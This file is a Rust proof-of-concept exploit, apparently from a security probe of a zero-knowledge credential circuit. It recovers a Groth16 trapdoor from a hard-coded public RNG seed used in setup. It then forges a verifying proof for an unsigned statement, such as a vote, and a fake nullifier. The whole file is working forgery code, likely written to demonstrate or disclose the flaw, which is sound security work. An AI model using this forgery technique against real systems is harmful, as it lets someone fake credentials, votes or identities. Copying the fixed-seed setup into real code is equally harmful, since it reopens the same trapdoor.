//! `circuit_setup()` in show_vrc.rs runs Groth16 setup with ChaCha8Rng::from_seed([1u8; 32]).
//! ark-groth16 0.5 draws alpha, beta, gamma, delta and the G1/G2 generators first from that rng,
//! so anyone can recompute the trapdoor and forge proofs for arbitrary public inputs.

use ark_bls12_381::{Bls12_381, Fr, G1Projective, G2Projective};
use ark_ec::{AffineRepr, CurveGroup};
use ark_ff::{Field, UniformRand};
use ark_groth16::{Groth16, Proof};
use ark_snark::SNARK;
use rand_chacha::{rand_core::SeedableRng, ChaCha8Rng};

use zkbk_probe::show_vrc::*;

fn main() {
    let (_pk, vk) = circuit_setup();

    // replay the setup's first draws
    let mut rng = ChaCha8Rng::from_seed([1u8; 32]);
    let alpha = Fr::rand(&mut rng);
    let beta = Fr::rand(&mut rng);
    let gamma = Fr::rand(&mut rng);
    let delta = Fr::rand(&mut rng);
    let g1 = G1Projective::rand(&mut rng);
    let g2 = G2Projective::rand(&mut rng);
    let recovered = vk.alpha_g1 == (g1 * alpha).into_affine()
        && vk.beta_g2 == (g2 * beta).into_affine()
        && vk.gamma_g2 == (g2 * gamma).into_affine()
        && vk.delta_g2 == (g2 * delta).into_affine();
    println!("trapdoor (alpha, beta, gamma, delta, g1, g2) recomputed from the public seed: {recovered}");

    // arbitrary statement: real issuer key and H(ipk), but a made-up nullifier and statement
    let honest = setup_witness(&Scenario::honest());
    let mut inputs = public_inputs(&honest);
    inputs[1] = Fr::from(1234u64); // statement digest (e.g. a vote) nobody signed
    inputs[2] = Fr::from(1u64); // context pseudonym / nullifier of nobody
    let mut vk_x = vk.gamma_abc_g1[0].into_group();
    for (x, ic) in inputs.iter().zip(vk.gamma_abc_g1.iter().skip(1)) {
        vk_x += *ic * x;
    }
    let mut r2 = ChaCha8Rng::from_seed([99u8; 32]);
    let (a, b) = (Fr::rand(&mut r2), Fr::rand(&mut r2));
    let d_inv = delta.inverse().unwrap();
    let c = g1 * ((a * b - alpha * beta) * d_inv) - vk_x * (gamma * d_inv);
    let forged = Proof::<Bls12_381> { a: (g1 * a).into_affine(), b: (g2 * b).into_affine(), c: c.into_affine() };
    println!(
        "forged proof for nullifier = 1, statement = 1234 verifies: {}",
        Groth16::<Bls12_381>::verify(&vk, &inputs, &forged).unwrap()
    );
}
